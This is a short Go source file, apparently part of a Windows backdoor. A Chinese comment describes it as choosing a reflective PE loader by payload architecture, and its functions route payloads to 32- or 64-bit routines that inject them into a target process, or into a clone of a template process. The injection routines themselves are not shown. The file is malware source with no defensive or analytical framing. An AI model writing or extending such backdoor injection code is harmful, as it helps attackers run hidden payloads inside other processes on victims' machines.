//go:build windows && amd64

package main

// x64 后门按载荷 PE 机器选择反射加载器：PE32 注入 WOW64 x86 目标，PE32+ 注入
// x64 目标。目标进程架构与载荷机器是否匹配由各加载器校验。

func injectPEPayload(pid int, peData []byte) error {
	machine, err := peMachine(peData)
	if err != nil {
		return err
	}
	switch machine {
	case peMachineI386:
		return injectPEPayload32(pid, peData)
	case peMachineAMD64:
		return injectPEPayload64(pid, peData)
	default:
		return unsupportedPEPayloadMachine(machine)
	}
}

func cloneAndInjectPE(templatePID int, peData []byte) error {
	machine, err := peMachine(peData)
	if err != nil {
		return err
	}
	switch machine {
	case peMachineI386:
		return cloneAndInjectPE32(templatePID, peData)
	case peMachineAMD64:
		return cloneAndInjectPE64(templatePID, peData)
	default:
		return unsupportedPEPayloadMachine(machine)
	}
}
